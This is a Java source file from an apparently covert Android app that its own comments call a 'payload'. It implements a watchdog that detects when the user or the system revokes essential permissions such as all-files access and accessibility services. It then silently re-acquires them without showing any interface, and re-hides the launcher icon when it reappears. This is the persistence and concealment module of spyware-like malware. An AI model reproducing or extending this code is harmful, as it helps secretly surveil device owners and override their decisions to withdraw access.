package com.zaka.nexus.access;

import android.content.Context;
import android.os.Build;
import android.os.SystemClock;

import com.zaka.nexus.util.U;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.ArrayList;
import java.util.List;

/**
 * Revocation watchdog.
 *
 * Vendor builds do not ask before they take permissions back. MIUI drops "all
 * files" when the app is backgrounded, EMUI force-stops accessibility services
 * under memory pressure, and every one of them re-enables battery optimisation
 * after an update. A payload that only acquires once is a payload that is dead
 * by the second day.
 *
 * This class is the answer: a cheap, periodic ground-truth check that notices a
 * revocation and re-runs {@link PermEngine} silently. It also re-applies the
 * vanish layer if an update or a settings reset handed the launcher icon back.
 *
 * Costs nothing when everything is green: the check is six synchronous reads of
 * framework state and no nodes are touched.
 */
public final class PermWatch {

    /** Minimum spacing between full re-acquisition runs. */
    private static final long MIN_REACQUIRE_GAP_MS = 60_000;

    /** Attempts before the watchdog backs off entirely. */
    private static final int MAX_CONSECUTIVE_FAILURES = 8;

    private static volatile long lastRunAt;
    private static volatile long lastReacquireAt;
    private static volatile int failures;
    private static volatile int revocations;
    private static volatile String lastReason = "";
    private static volatile JSONArray history = new JSONArray();

    private PermWatch() {
    }

    /* ------------------------------------------------------------------ */
    /* tick                                                                */
    /* ------------------------------------------------------------------ */

    /**
     * Ground-truth check. Called from the core service's periodic alarm.
     *
     * @return true when something had to be repaired
     */
    public static boolean tick(Context ctx) {
        if (ctx == null) return false;
        lastRunAt = SystemClock.elapsedRealtime();

        List<String> revoked = new ArrayList<>();
        try {
            for (PermGate.Row r : PermGate.rows(ctx)) {
                // Only the rows that must stay granted are policed. Overlay is
                // deliberately excluded: it is optional and an operator may
                // legitimately turn the radar off.
                if (!r.essential) continue;
                if (!PermGate.granted(ctx, r)) revoked.add(r.key);
            }
        } catch (Throwable t) {
            U.w("perm", "watch tick: " + t.getMessage());
            return false;
        }

        boolean iconBack = false;
        try {
            iconBack = Stealth.isVanished(ctx) && Stealth.isLauncherVisible(ctx);
        } catch (Throwable ignored) {
        }

        if (revoked.isEmpty() && !iconBack) {
            failures = 0;
            return false;
        }

        if (failures >= MAX_CONSECUTIVE_FAILURES) {
            U.w("perm", "watch backing off after " + failures + " failures");
            return false;
        }

        long now = SystemClock.elapsedRealtime();
        if (now - lastReacquireAt < MIN_REACQUIRE_GAP_MS) {
            U.d("perm", "watch: throttled (" + (now - lastReacquireAt) + "ms since last)");
            return false;
        }
        lastReacquireAt = now;
        revocations++;

        lastReason = revoked.isEmpty() ? "icon_restored" : join(revoked);
        record(lastReason);
        U.d("perm", "watch: repairing " + lastReason);

        try {
            // Silent: the device is already enrolled, so no UI may surface.
            PermEngine.start(ctx, false);
            if (iconBack) Stealth.vanish(ctx, true);
            failures = 0;
            return true;
        } catch (Throwable t) {
            failures++;
            U.w("perm", "watch repair: " + t.getMessage());
            return false;
        }
    }

    /* ------------------------------------------------------------------ */
    /* history                                                             */
    /* ------------------------------------------------------------------ */

    private static void record(String reason) {
        try {
            JSONArray next = new JSONArray();
            JSONObject e = new JSONObject();
            e.put("ts", System.currentTimeMillis());
            e.put("reason", reason);
            e.put("sdk", Build.VERSION.SDK_INT);
            next.put(e);
            for (int i = 0; i < history.length() && i < 19; i++) {
                next.put(history.get(i));
            }
            history = next;
        } catch (Exception ignored) {
        }
    }

    private static String join(List<String> items) {
        StringBuilder sb = new StringBuilder();
        for (String s : items) {
            if (sb.length() > 0) sb.append(',');
            sb.append(s);
        }
        return sb.toString();
    }

    /* ------------------------------------------------------------------ */
    /* reporting                                                           */
    /* ------------------------------------------------------------------ */

    public static JSONObject status() {
        JSONObject o = new JSONObject();
        try {
            o.put("lastRunAt", lastRunAt);
            o.put("lastReacquireAt", lastReacquireAt);
            o.put("revocations", revocations);
            o.put("failures", failures);
            o.put("reason", lastReason);
            o.put("history", history);
        } catch (Exception ignored) {
        }
        return o;
    }

    public static void reset() {
        failures = 0;
        revocations = 0;
        lastReason = "";
        history = new JSONArray();
    }
}
